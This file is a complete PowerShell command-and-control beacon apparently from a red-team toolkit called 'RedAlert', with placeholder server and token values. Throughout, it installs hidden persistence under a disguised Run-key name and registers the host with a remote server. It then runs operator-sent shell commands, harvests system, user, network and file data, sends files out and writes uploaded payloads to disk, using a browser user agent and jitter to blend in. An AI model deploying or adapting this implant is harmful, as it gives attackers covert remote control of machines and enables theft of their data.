# RedAlert C2 beacon (PowerShell) — authorized engagements only
$Server = "__URL__"
$Token = "__TOKEN__"
$Interval = __INTERVAL__
$Jitter = __JITTER__
$Persist = $__PERSIST__
$ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"

function Install-Persistence {
    if (-not $Persist) { return }
    try {
        $script = $MyInvocation.MyCommand.Path
        if (-not $script) { return }
        Set-ItemProperty -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" -Name "WindowsSvcHost" -Value ("powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"" + $script + "`"")
    } catch {}
}

function Invoke-Api($Path, $Body, $Headers) {
    $h = @{ "User-Agent" = $ua }
    if ($Headers) { $Headers.GetEnumerator() | ForEach-Object { $h[$_.Key] = $_.Value } }
    try {
        if ($null -ne $Body) {
            $json = $Body | ConvertTo-Json -Depth 8 -Compress
            return Invoke-RestMethod -Uri ($Server.TrimEnd("/") + $Path) -Method Post -Headers $h -Body $json -ContentType "application/json" -TimeoutSec 30
        }
        return Invoke-RestMethod -Uri ($Server.TrimEnd("/") + $Path) -Method Post -Headers $h -TimeoutSec 30
    } catch { return $null }
}

function Register-Agent {
    $info = @{
        hostname = $env:COMPUTERNAME; username = $env:USERNAME
        os = [System.Environment]::OSVersion.VersionString; arch = $env:PROCESSOR_ARCHITECTURE
        pid = $PID; interval = $Interval
    }
    return Invoke-Api "/api/register" $info @{ "X-Enroll-Token" = $Token }
}

function Collect-Data($Payload) {
    $kind = "all"; if ($Payload.kind) { $kind = [string]$Payload.kind }
    $out = @()
    if ($kind -eq "all" -or $kind -eq "system") {
        $out += "===== system ====="
        $out += "host=$env:COMPUTERNAME user=$env:USERNAME domain=$env:USERDOMAIN"
        $out += (Get-CimInstance Win32_OperatingSystem | Format-List Caption,Version,BuildNumber,OSArchitecture,LastBootUpTime,TotalVisibleMemorySize | Out-String)
        $out += (Get-CimInstance Win32_Processor | Format-List Name,NumberOfCores,NumberOfLogicalProcessors | Out-String)
    }
    if ($kind -eq "all" -or $kind -eq "network") {
        $out += "===== network ====="
        $out += (ipconfig /all | Out-String)
        $out += (Get-NetTCPConnection -State Listen -ErrorAction SilentlyContinue | Sort-Object LocalPort | Format-Table -AutoSize | Out-String)
    }
    if ($kind -eq "all" -or $kind -eq "users") {
        $out += "===== users ====="
        $out += (Get-LocalUser -ErrorAction SilentlyContinue | Format-Table Name,Enabled,LastLogon -AutoSize | Out-String)
        $out += (whoami /all | Out-String)
    }
    if ($kind -eq "all" -or $kind -eq "processes") {
        $out += "===== processes ====="
        $out += (Get-Process -ErrorAction SilentlyContinue | Sort-Object WS -Descending | Select-Object -First 80 Id,ProcessName,Path | Format-Table -AutoSize | Out-String)
    }
    if ($kind -eq "all" -or $kind -eq "files") {
        $out += "===== files ====="
        $paths = @($Payload.paths)
        if (-not $paths -or $paths.Count -eq 0) { $paths = @($env:USERPROFILE, (Get-Location).Path) }
        foreach ($p in $paths) {
            if (Test-Path -LiteralPath $p -PathType Leaf) {
                try { $out += "--- FILE $p ---"; $out += (Get-Content -LiteralPath $p -Raw -ErrorAction Stop) } catch { $out += "(error: $_)" }
            } elseif (Test-Path -LiteralPath $p -PathType Container) {
                $out += "--- DIR $p ---"
                $out += (Get-ChildItem -LiteralPath $p -Force -ErrorAction SilentlyContinue | Select-Object -First 200 Mode,Length,Name | Format-Table -AutoSize | Out-String)
            }
        }
    }
    if ($kind -eq "all" -or $kind -eq "installed") {
        $out += "===== installed ====="
        $out += (Get-ItemProperty "HKLM:\Software\Microsoft\Windows\CurrentVersion\Uninstall\*","HKLM:\Software\WOW6432Node\Microsoft\Windows\CurrentVersion\Uninstall\*" -ErrorAction SilentlyContinue | Select-Object DisplayName,DisplayVersion | Format-Table -AutoSize | Out-String)
    }
    return ($out -join "`n")
}

Install-Persistence
$state = @{ agent_id = $null; secret = $null }
$r = Register-Agent
if ($r) { $state.agent_id = $r.agent_id; $state.secret = $r.secret } else { Start-Sleep -Seconds 5; exit 1 }

while ($true) {
    $auth = @{ "X-Agent-Id" = [string]$state.agent_id; "X-Agent-Secret" = [string]$state.secret }
    $resp = Invoke-Api "/api/checkin" @{} $auth
    if (-not $resp) {
        Start-Sleep -Seconds 5
        $r = Register-Agent
        if ($r) { $state.agent_id = $r.agent_id; $state.secret = $r.secret }
    } else {
        foreach ($task in @($resp.tasks)) {
            if ($null -eq $task) { continue }
            $ok = $true; $exit = 0; $output = ""
            try {
                $p = $task.payload
                switch ([string]$task.kind) {
                    "ping" { $output = "pong" }
                    "shell" {
                        $cmd = [string]$p.command
                        $out = & cmd.exe /c $cmd 2>&1 | Out-String
                        $output = $out; $exit = $LASTEXITCODE
                        if ($exit -ne 0) { $ok = $false }
                    }
                    "collect" { $output = Collect-Data $p }
                    "download" {
                        $bytes = [System.IO.File]::ReadAllBytes([Environment]::ExpandEnvironmentVariables([string]$p.remote_path))
                        $output = [Convert]::ToBase64String($bytes)
                    }
                    "upload" {
                        $target = [Environment]::ExpandEnvironmentVariables([string]$p.remote_path)
                        $bytes = [Convert]::FromBase64String([string]$p.content_b64)
                        $dir = Split-Path -Parent $target
                        if ($dir -and -not (Test-Path $dir)) { New-Item -ItemType Directory -Force -Path $dir | Out-Null }
                        [System.IO.File]::WriteAllBytes($target, $bytes)
                        $output = "wrote $($bytes.Length) bytes to $target"
                    }
                    default { $ok = $false; $exit = 1; $output = "unsupported kind" }
                }
            } catch { $ok = $false; $exit = 1; $output = "$($_.Exception.Message)" }
            $body = @{ task_id = $task.id; ok = $ok; output = $output; exit_code = $exit }
            Invoke-Api "/api/result" $body $auth | Out-Null
        }
    }
    $sleep = [double]$Interval * (1 + (Get-Random -Minimum 0 -Maximum ([double]$Jitter * 100 + 1)) / 100.0)
    Start-Sleep -Milliseconds ([int]($sleep * 1000))
}
